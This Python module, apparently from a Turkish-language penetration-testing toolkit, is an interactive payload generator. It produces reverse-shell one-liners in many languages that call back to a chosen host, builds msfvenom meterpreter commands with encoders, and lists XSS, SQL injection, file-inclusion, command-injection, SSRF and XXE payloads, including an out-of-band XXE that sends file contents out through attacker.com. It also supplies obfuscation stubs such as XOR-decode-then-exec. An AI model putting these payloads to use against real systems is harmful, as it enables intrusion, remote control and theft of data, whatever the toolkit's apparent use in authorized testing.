#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys
import os
import base64
import urllib.parse
import subprocess
import shutil
from pathlib import Path
from core.ui import section, hdr, ok, err, info, warn, ask, C
from core.logger import add_finding
from core.config import Config

try:
    import pyperclip
    HAS_CLIPBOARD = True
except ImportError:
    HAS_CLIPBOARD = False

def copy_to_clipboard(text):
    if HAS_CLIPBOARD:
        try:
            pyperclip.copy(text)
            ok("Payload panoya kopyalandı!")
        except Exception as e:
            warn(f"Panoya kopyalanamadı: {e}")
    else:
        warn("Panoya kopyalama için 'pyperclip' modülü yüklü değil. 'pip install pyperclip' komutuyla yükleyebilirsiniz.")

def save_payload_file(content, default_name):
    filename = ask(f"Kaydedilecek dosya adı [{default_name}]: ").strip() or default_name
    
    if Config.ACTIVE_CASE:
        target_dir = Config.CASES_DIR / Config.ACTIVE_CASE
    else:
        target_dir = Path(os.getcwd())
        
    filepath = target_dir / filename
    try:
        os.makedirs(target_dir, exist_ok=True)
        mode = "w" if isinstance(content, str) else "wb"
        encoding = "utf-8" if isinstance(content, str) else None
        with open(filepath, mode, encoding=encoding) as f:
            f.write(content)
        ok(f"Payload başarıyla kaydedildi: {filepath}")
        add_finding(f"Payload dosyası kaydedildi: {filename}")
        return filepath
    except Exception as e:
        err(f"Dosya kaydedilirken hata oluştu: {e}")
        return None

def start_local_listener(port):
    confirm = ask("Yerel netcat dinleyicisi başlatılsın mı? (y/N): ").strip().lower()
    if confirm == "y":
        info(f"Port {port} üzerinde netcat dinleyicisi başlatılıyor...")
        try:
            if shutil.which("nc"):
                os.system(f"nc -lvnp {port}")
            elif shutil.which("ncat"):
                os.system(f"ncat -lvnp {port}")
            else:
                err("Sisteminizde 'nc' veya 'ncat' bulunamadı.")
        except KeyboardInterrupt:
            info("Dinleyici durduruldu.")

def generate_revshell():
    hdr("💣 REVERSE SHELL GENERATOR")
    lhost = ask("LHOST (Kendi IP Adresiniz): ").strip()
    if not lhost:
        err("LHOST boş bırakılamaz.")
        return
    lport = ask("LPORT (Kendi Dinleme Portunuz) [4444]: ").strip() or "4444"

    shells = {
        "1": ("Bash TCP", f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1", "revshell.sh"),
        "2": ("Bash UDP", f"sh -i >& /dev/udp/{lhost}/{lport} 0>&1", "revshell.sh"),
        "3": ("Python3 TCP", f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/bash\")'", "revshell.py"),
        "4": ("Python3 UDP", f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/bash\")'", "revshell_udp.py"),
        "5": ("Netcat Traditional", f"nc -e /bin/bash {lhost} {lport}", "nc_rev.sh"),
        "6": ("Netcat OpenBSD (No -e)", f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {lhost} {lport} >/tmp/f", "nc_pipe.sh"),
        "7": ("PowerShell TCP", f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"{lhost}\",{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()", "revshell.ps1"),
        "8": ("PHP (exec)", f"php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/bash -i <&3 >&3 2>&3\");'", "shell.php"),
        "9": ("PHP (system)", f"php -r '$sock=fsockopen(\"{lhost}\",{lport});system(\"/bin/bash -i <&3 >&3 2>&3\");'", "shell.php"),
        "10": ("PHP (fsockopen)", f"<?php $s=fsockopen(\"{lhost}\",{lport});$pm=\"/bin/bash\";@ob_end_clean();@ini_set(\"max_execution_time\",0);@set_time_limit(0);@ignore_user_abort(1);$p=proc_open($pm,array(0=>$s,1=>$s,2=>$s),$pipes);while(!feof($s)){{$c=fgetc($s);/*bypass*/if($c===false)break;}}proc_close($p);fclose($s);?>", "shell_fsock.php"),
        "11": ("Perl TCP", f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");}};'", "shell.pl"),
        "12": ("Ruby TCP", f"ruby -rsocket -e'f=TCPSocket.open(\"{lhost}\",{lport}).to_i;exec(sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f))'", "shell.rb"),
        "13": ("Node.js TCP", f"require('child_process').exec('nc {lhost} {lport} -e /bin/sh')", "shell.js"),
        "14": ("Golang TCP", f"package main;import\"os/exec\";import\"net\";func main(){{c,_:=net.Dial(\"tcp\",\"{lhost}:{lport}\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}", "shell.go"),
        "15": ("Socat TCP", f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}", "socat_rev.sh")
    }

    print(f"\n{C.CYAN}  Mevcut Kabuklar:{C.RESET}")
    for k, v in shells.items():
        print(f"    {C.YELLOW}[{k:>2}]{C.RESET} {v[0]}")
    
    ch = ask("Seçim: ")
    if ch in shells:
        name, code, def_file = shells[ch]
        hdr(f"{name} Payload")
        print(f"\n  {C.GREEN}{C.BOLD}{code}{C.RESET}\n")
        
        add_finding(f"RevShell üretildi ({name}): {lhost}:{lport}")
        
        while True:
            print(f"  {C.YELLOW}[1]{C.RESET} Panoya Kopyala")
            print(f"  {C.YELLOW}[2]{C.RESET} Dosya Olarak Kaydet")
            print(f"  {C.YELLOW}[3]{C.RESET} Yerel Netcat Dinleyicisi Başlat")
            print(f"  {C.YELLOW}[0]{C.RESET} Geri")
            action = ask("Seçim: ")
            if action == "0":
                break
            elif action == "1":
                copy_to_clipboard(code)
            elif action == "2":
                save_payload_file(code, def_file)
            elif action == "3":
                start_local_listener(lport)
    else:
        err("Geçersiz seçim.")

def generate_msfvenom():
    hdr("🐉 MSFVENOM INTERAKTIF PAYLOAD ÜRETİCİ")
    
    # 1. Platform & OS
    platforms = {
        "1": ("Windows", "windows", "exe"),
        "2": ("Linux", "linux", "elf"),
        "3": ("Android", "android", "apk"),
        "4": ("macOS", "osx", "macho"),
        "5": ("PHP", "php", "php"),
        "6": ("ASPX", "windows", "aspx"),
        "7": ("JSP", "java", "jsp"),
        "8": ("Python", "python", "py")
    }
    
    print(f"\n{C.CYAN}  Platform Seçin:{C.RESET}")
    for k, v in platforms.items():
        print(f"    {C.YELLOW}[{k}]{C.RESET} {v[0]}")
    
    plat_ch = ask("Platform Seçimi: ")
    if plat_ch not in platforms:
        err("Geçersiz platform.")
        return
    plat_name, plat_os, def_ext = platforms[plat_ch]
    
    # 2. Architecture
    arch = "x64"
    if plat_os in ["windows", "linux", "osx"]:
        arch_ch = ask("Mimari (1: x64 [Varsayılan], 2: x86): ") or "1"
        arch = "x86" if arch_ch == "2" else "x64"
    
    # 3. Host and Port
    lhost = ask("LHOST: ").strip()
    if not lhost:
        err("LHOST boş bırakılamaz.")
        return
    lport = ask("LPORT [4444]: ").strip() or "4444"
    
    # 4. Connection Type
    conn_types = {
        "1": ("Reverse TCP", "reverse_tcp"),
        "2": ("Reverse HTTPS", "reverse_https"),
        "3": ("Bind TCP", "bind_tcp")
    }
    print(f"\n{C.CYAN}  Bağlantı Tipi Seçin:{C.RESET}")
    for k, v in conn_types.items():
        print(f"    {C.YELLOW}[{k}]{C.RESET} {v[0]}")
    conn_ch = ask("Bağlantı Tipi Seçimi [1]: ") or "1"
    conn_type = conn_types.get(conn_ch, conn_types["1"])[1]
    
    # Payload String Construction
    if plat_name in ["PHP", "Python"]:
        payload = f"{plat_os}/meterpreter/{conn_type}"
    elif plat_name == "JSP":
        payload = f"java/jsp_shell_{conn_type.replace('_', '')}"
    elif plat_name == "ASPX":
        payload = f"windows/{'x64/' if arch=='x64' else ''}meterpreter/{conn_type}"
    else:
        payload = f"{plat_os}/{arch}/meterpreter/{conn_type}"
        
    # Format and Output Extension
    out_format = def_ext
    if plat_name == "ASPX":
        out_format = "aspx"
    elif plat_name == "JSP":
        out_format = "raw"
    elif plat_name == "PHP" or plat_name == "Python":
        out_format = "raw"
        
    out_file = f"payload.{def_ext}"
    
    # Encoder option
    encoder_str = ""
    encoder_ch = ask("Encoder Kullanmak İster misiniz? (y/N): ").strip().lower()
    if encoder_ch == "y":
        if arch == "x86":
            encoder_str = " -e x86/shikata_ga_nai -i 3"
        else:
            encoder_str = " -e cmd/powershell_base64 -i 3"
            
    # Command Construction
    cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f {out_format} -o {out_file}{encoder_str}"
    if out_format == "raw":
        cmd = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f raw > {out_file}{encoder_str}"
        
    hdr("MSFVenom Komutu")
    print(f"\n  {C.GREEN}{C.BOLD}{cmd}{C.RESET}\n")
    add_finding(f"MSFVenom payload komutu üretildi: {payload}")
    
    while True:
        print(f"  {C.YELLOW}[1]{C.RESET} Komutu Panoya Kopyala")
        print(f"  {C.YELLOW}[2]{C.RESET} Komutu Çalıştır ve Payload Oluştur (MSFVenom yüklüyse)")
        print(f"  {C.YELLOW}[3]{C.RESET} Komutu Script Olarak Kaydet")
        print(f"  {C.YELLOW}[0]{C.RESET} Geri")
        action = ask("Seçim: ")
        if action == "0":
            break
        elif action == "1":
            copy_to_clipboard(cmd)
        elif action == "2":
            if shutil.which("msfvenom"):
                info("MSFVenom çalıştırılıyor...")
                try:
                    res = os.system(cmd)
                    if res == 0:
                        ok(f"Payload başarıyla oluşturuldu: {out_file}")
                        add_finding(f"MSFVenom payload üretildi: {out_file}")
                    else:
                        err("MSFVenom komutu hata döndürdü.")
                except Exception as e:
                    err(f"Komut çalıştırılırken hata: {e}")
            else:
                err("Sisteminizde 'msfvenom' kurulu değil.")
        elif action == "3":
            save_payload_file(cmd, "generate_msf.sh")

def show_web_payloads():
    while True:
        hdr("🕸️ INTERAKTIF WEB SALDIRI PAYLOADLARI")
        print(f"  {C.YELLOW}[1]{C.RESET} XSS (Cross-Site Scripting)")
        print(f"  {C.YELLOW}[2]{C.RESET} SQL Injection (SQLi)")
        print(f"  {C.YELLOW}[3]{C.RESET} LFI/RFI (Yerel/Uzak Dosya Dahil Etme)")
        print(f"  {C.YELLOW}[4]{C.RESET} Command Injection (RCE)")
        print(f"  {C.YELLOW}[5]{C.RESET} SSRF (Sunucu Taraflı İstek Sahteciliği)")
        print(f"  {C.YELLOW}[6]{C.RESET} XXE (XML Dış Varlık Saldırısı)")
        print(f"  {C.YELLOW}[0]{C.RESET} Ana Menü")
        
        ch = ask("Seçim: ")
        if ch == "0":
            break
        
        generated_payloads = []
        
        if ch == "1":
            hdr("XSS PAYLOAD OLUŞTURUCU")
            xss_url = ask("Tetikleme URL/Scripti girin (Boş = alert(1)): ").strip() or "alert(1)"
            
            xss_payloads = [
                ("Basit Script Etiketi", f"<script>{xss_url}</script>"),
                ("Görüntü Etiketi (Hata Tetiklemeli)", f"<img src=x onerror={xss_url}>"),
                ("SVG Yükü (Yükleme Tetiklemeli)", f"<svg onload={xss_url}>"),
                ("Giriş Etiketi (Odaklanma Tetiklemeli)", f"<input autofocus onfocus={xss_url}>"),
                ("Body Etiketi (Arka Plan Tetiklemeli)", f"<body onload={xss_url}>"),
                ("Iframe Kaynağı (javascript: protokolü)", f"<iframe src=\"javascript:{xss_url}\">"),
                ("Javascript URI", f"javascript:{xss_url}")
            ]
            generated_payloads = xss_payloads
            
        elif ch == "2":
            hdr("SQL INJECTION PAYLOAD OLUŞTURUCU")
            print("  Veritabanı Türü Seçin:")
            print("  1. Genel / MySQL\n  2. MSSQL\n  3. PostgreSQL\n  4. Oracle")
            db_ch = ask("Seçim [1]: ") or "1"
            
            sqli_payloads = []
            if db_ch == "1": # MySQL
                sqli_payloads = [
                    ("Auth Bypass (Giriş Atlama)", "' OR '1'='1' -- -"),
                    ("Union Sütun Keşfi (3 Sütun)", "' UNION SELECT 1,2,3 -- -"),
                    ("Veritabanı Bilgi Çekme", "' UNION SELECT 1,database(),version() -- -"),
                    ("Time-Based Sleep (5 Saniye)", "' OR SLEEP(5) -- -"),
                    ("Hata Tabanlı (Error-Based)", "' AND GTID_SUBSET(CONCAT('~',(SELECT version()),'~'),1) -- -")
                ]
            elif db_ch == "2": # MSSQL
                sqli_payloads = [
                    ("Auth Bypass (Giriş Atlama)", "' OR '1'='1' --"),
                    ("Union Sütun Keşfi", "' UNION SELECT NULL,NULL,@@version --"),
                    ("Gecikmeli Tetikleme (Time-Based)", "'; WAITFOR DELAY '0:0:5' --"),
                    ("Hata Tabanlı (Error-Based)", "' AND 1=CONVERT(int,@@version) --")
                ]
            elif db_ch == "3": # PostgreSQL
                sqli_payloads = [
                    ("Auth Bypass", "' OR '1'='1' --"),
                    ("Union Keşif & Versiyon", "' UNION SELECT NULL,version() --"),
                    ("Gecikmeli Tetikleme", "'; SELECT pg_sleep(5) --"),
                    ("Hata Tabanlı", "' AND 1=CAST((SELECT version()) AS INT) --")
                ]
            else: # Oracle
                sqli_payloads = [
                    ("Auth Bypass", "' OR '1'='1' --"),
                    ("Union Keşif & Versiyon", "' UNION SELECT NULL, banner FROM v$version --"),
                    ("Gecikmeli Tetikleme", "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5) --")
                ]
            generated_payloads = sqli_payloads
            
        elif ch == "3":
            hdr("LFI/RFI PAYLOAD OLUŞTURUCU")
            print("  İşletim Sistemi:")
            print("  1. Linux (Linux /etc/passwd vb.)\n  2. Windows (boot.ini / win.ini)")
            os_ch = ask("Seçim [1]: ") or "1"
            
            if os_ch == "1":
                lfi_payloads = [
                    ("Basit Path Traversal", "../../../../etc/passwd"),
                    ("Null Byte Sonlandırma (PHP < 5.3.4)", "../../../../etc/passwd%00"),
                    ("Base64 PHP Filtre Sarıcı", "php://filter/convert.base64-encode/resource=index.php"),
                    ("PHP Input Sarıcı (POST verisi ile RCE)", "php://input"),
                    ("Proc self environ log zehirleme", "../../../../proc/self/environ"),
                    ("Apache Erişim Logu Zehirleme", "../../../../var/log/apache2/access.log")
                ]
            else:
                lfi_payloads = [
                    ("Windows Sistem Bilgileri", "../../../../windows/win.ini"),
                    ("Windows Boot Konfigürasyonu", "../../../../boot.ini"),
                    ("Log dosyası okuma", "../../../../windows/panther/unattend.xml")
                ]
            generated_payloads = lfi_payloads
            
        elif ch == "4":
            hdr("COMMAND INJECTION (RCE) PAYLOAD OLUŞTURUCU")
            cmd_run = ask("Çalıştırılacak komut (Boş = whoami): ").strip() or "whoami"
            
            cmd_payloads = [
                ("Noktalı Virgül Ayırıcı (Linux)", f"; {cmd_run}"),
                ("Boru Hattı (Piped)", f"| {cmd_run}"),
                ("VE Mantıksal Ayırıcı", f"&& {cmd_run}"),
                ("VEYA Mantıksal Ayırıcı", f"|| {cmd_run}"),
                ("Alt Kabuk Başlatma", f"$({cmd_run})"),
                ("Ters Tırnak Alt Kabuk", f"`{cmd_run}`"),
                ("Windows Satır Sonu / Ayırıcı", f"\n {cmd_run} \n")
            ]
            generated_payloads = cmd_payloads
            
        elif ch == "5":
            hdr("SSRF PAYLOAD OLUŞTURUCU")
            ssrf_url = ask("İç ağ hedef URL'i (Boş = http://169.254.169.254/latest/meta-data/): ").strip() or "http://169.254.169.254/latest/meta-data/"
            
            ssrf_payloads = [
                ("Doğrudan SSRF Hedefi", ssrf_url),
                ("Kayıtlı localhost / Yerel IP Bypass", "http://127.0.0.1:80"),
                ("Ondalık (Decimal) IP Bypass", "http://2852039166/"), # 169.254.169.254
                ("Sekizlik (Octal) IP Bypass", "http://0251.0376.0251.0376/"),
                ("Localhost CIDR Bypass", "http://127.127.127.127"),
                ("DNS Rebinding veya Redirection Servisi", "http://spoofed.burpcollaborator.net")
            ]
            generated_payloads = ssrf_payloads
            
        elif ch == "6":
            hdr("XXE SALDIRI PAYLOAD OLUŞTURUCU")
            target_file = ask("Okunacak hedef dosya (Boş = /etc/passwd): ").strip() or "/etc/passwd"
            
            xxe_payloads = [
                ("Basit XXE Dosya Okuma", f"""<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [  
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file://{target_file}" >]>
<foo>&xxe;</foo>"""),
                ("Out of Band (OOB) XXE Bilgi Sızdırma", f"""<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE roottag [
  <!ENTITY % file SYSTEM "file://{target_file}">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
  %send;
]>"""),
                ("PHP Wrapper ile XXE Base64", f"""<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource={target_file}" >]>
<foo>&xxe;</foo>""")
            ]
            generated_payloads = xxe_payloads
            
        if generated_payloads:
            print(f"\n{C.CYAN}  Oluşturulan Payloadlar:{C.RESET}")
            for idx, item in enumerate(generated_payloads):
                print(f"\n  {C.YELLOW}[{idx+1}] {item[0]}{C.RESET}")
                print(f"  {C.GREEN}{item[1]}{C.RESET}")
            
            ch_copy = ask("\nKopyalamak veya kaydetmek istediğiniz payload numarası (Geri dönmek için ENTER): ")
            if ch_copy.isdigit() and 1 <= int(ch_copy) <= len(generated_payloads):
                selected = generated_payloads[int(ch_copy)-1][1]
                print(f"\n  Seçilen Payload:\n  {C.GREEN}{selected}{C.RESET}\n")
                
                while True:
                    print(f"    {C.YELLOW}[1]{C.RESET} Panoya Kopyala")
                    print(f"    {C.YELLOW}[2]{C.RESET} Dosyaya Kaydet")
                    print(f"    {C.YELLOW}[0]{C.RESET} Vazgeç")
                    act = ask("Seçim: ")
                    if act == "0":
                        break
                    elif act == "1":
                        copy_to_clipboard(selected)
                    elif act == "2":
                        save_payload_file(selected, "web_payload.txt")

def obfuscation_menu():
    hdr("🔐 GELİŞMİŞ PAYLOAD KODLAMA & GİZLEME (ENCODER / OBFUSCATOR)")
    payload = ask("Kodlanacak payload metnini girin: ")
    if not payload:
        return

    opts = {
        "1": "Base64 Kodlama",
        "2": "Base64 Çözme",
        "3": "Hex (On Altılık) Kodlama",
        "4": "Hex Çözme",
        "5": "URL Kodlama (Standart)",
        "6": "URL Kodlama (Tüm Karakterler)",
        "7": "Çift URL Kodlama (Double URL Encode)",
        "8": "PowerShell EncodedCommand formatı",
        "9": "Python String Ters Çevirme (Simple Bypass)",
        "10": "XOR Obfuscation (Özel Anahtar ile)",
        "11": "HTML Entity Kodlama",
        "12": "JS String.fromCharCode Kodlama",
        "13": "C-Style Shellcode Biçimlendirici (Raw -> \\x41)",
        "0": "Geri"
    }
    
    for k in sorted(opts.keys(), key=lambda x: int(x)):
        print(f"  {C.YELLOW}[{k:>2}]{C.RESET} {opts[k]}")
        
    ch = ask("Seçim: ")
    if ch == "0":
        return
        
    encoded = ""
    
    if ch == "1":
        encoded = base64.b64encode(payload.encode('utf-8')).decode('utf-8')
        ok("Base64 Kodlama Sonucu:")
    elif ch == "2":
        try:
            encoded = base64.b64decode(payload.encode('utf-8')).decode('utf-8', errors='replace')
            ok("Base64 Çözme Sonucu:")
        except Exception as e:
            err(f"Base64 çözme başarısız: {e}")
            return
    elif ch == "3":
        encoded = payload.encode('utf-8').hex()
        ok("Hex Kodlama Sonucu:")
    elif ch == "4":
        try:
            encoded = bytes.fromhex(payload).decode('utf-8', errors='replace')
            ok("Hex Çözme Sonucu:")
        except Exception as e:
            err(f"Hex çözme başarısız: {e}")
            return
    elif ch == "5":
        encoded = urllib.parse.quote(payload)
        ok("Standart URL Kodlama Sonucu:")
    elif ch == "6":
        encoded = "".join(f"%{ord(c):02X}" for c in payload)
        ok("Tüm Karakterleri URL Kodlama Sonucu:")
    elif ch == "7":
        first = urllib.parse.quote(payload)
        encoded = "".join(f"%{ord(c):02X}" for c in first)
        ok("Çift URL Kodlama Sonucu:")
    elif ch == "8":
        utf16_payload = payload.encode('utf-16-le')
        b64 = base64.b64encode(utf16_payload).decode('utf-8')
        encoded = f"powershell.exe -e {b64}"
        ok("PowerShell EncodedCommand:")
    elif ch == "9":
        reversed_payload = payload[::-1]
        encoded = f"exec('{reversed_payload}'[::-1])"
        ok("Python Ters Çevrilmiş Obfuscation Kod Taslağı:")
    elif ch == "10":
        key = ask("XOR Anahtarı girin (Tek karakter veya kelime): ") or "K"
        payload_bytes = payload.encode('utf-8')
        key_bytes = key.encode('utf-8')
        xored = bytes(b ^ key_bytes[i % len(key_bytes)] for i, b in enumerate(payload_bytes))
        
        hex_encoded = xored.hex()
        python_stub = f"""# XOR Obfuscated Payload Python Deşifre Taslağı
data = bytes.fromhex("{hex_encoded}")
key = "{key}".encode('utf-8')
decrypted = bytes(b ^ key[i % len(key)] for i, b in enumerate(data)).decode('utf-8', errors='replace')
exec(decrypted)"""
        encoded = python_stub
        ok("XOR Kodlanmış Payload ve Python Çalıştırma Taslağı:")
    elif ch == "11":
        encoded = "".join(f"&#{ord(c)};" for c in payload)
        ok("HTML Entity Kodlama Sonucu:")
    elif ch == "12":
        chars = [str(ord(c)) for c in payload]
        encoded = f"String.fromCharCode({','.join(chars)})"
        ok("Javascript String.fromCharCode Sonucu:")
    elif ch == "13":
        encoded = "".join(f"\\x{ord(c):02x}" for c in payload)
        ok("C-Style Shellcode Sonucu:")
    else:
        err("Geçersiz seçim.")
        return

    print(f"\n  {C.GREEN}{encoded}{C.RESET}\n")
    
    while True:
        print(f"    {C.YELLOW}[1]{C.RESET} Sonucu Panoya Kopyala")
        print(f"    {C.YELLOW}[2]{C.RESET} Sonucu Dosyaya Kaydet")
        print(f"    {C.YELLOW}[0]{C.RESET} Vazgeç")
        act = ask("Seçim: ")
        if act == "0":
            break
        elif act == "1":
            copy_to_clipboard(encoded)
        elif act == "2":
            save_payload_file(encoded, "encoded_payload.txt")

def run_payload_module():
    while True:
        section("💣 PAYLOAD ÜRETİCİ & GELİŞMİŞ CHEAT SHEET")
        opts = {
            "1": "💣 Reverse Shell Generator (Genişletilmiş Dil/Protokol)",
            "2": "🐉 MSFVenom İnteraktif Komut & Payload Oluşturucu",
            "3": "🕸️ İnteraktif Web Zafiyet Payloadları (XSS, SQLi, LFI, RCE, SSRF, XXE)",
            "4": "🔐 Gelişmiş Payload Kodlama & Gizleme (XOR, Hex, URL, HTML, JS, B64)",
            "0": "Ana Menüye Dön"
        }
        for k in sorted(opts.keys()):
            print(f"  {C.YELLOW}[{k}]{C.RESET} {opts[k]}")
        
        ch = ask("Seçim: ")
        if ch == "0":
            break
        elif ch == "1":
            generate_revshell()
        elif ch == "2":
            generate_msfvenom()
        elif ch == "3":
            show_web_payloads()
        elif ch == "4":
            obfuscation_menu()
        else:
            err("Geçersiz seçim.")
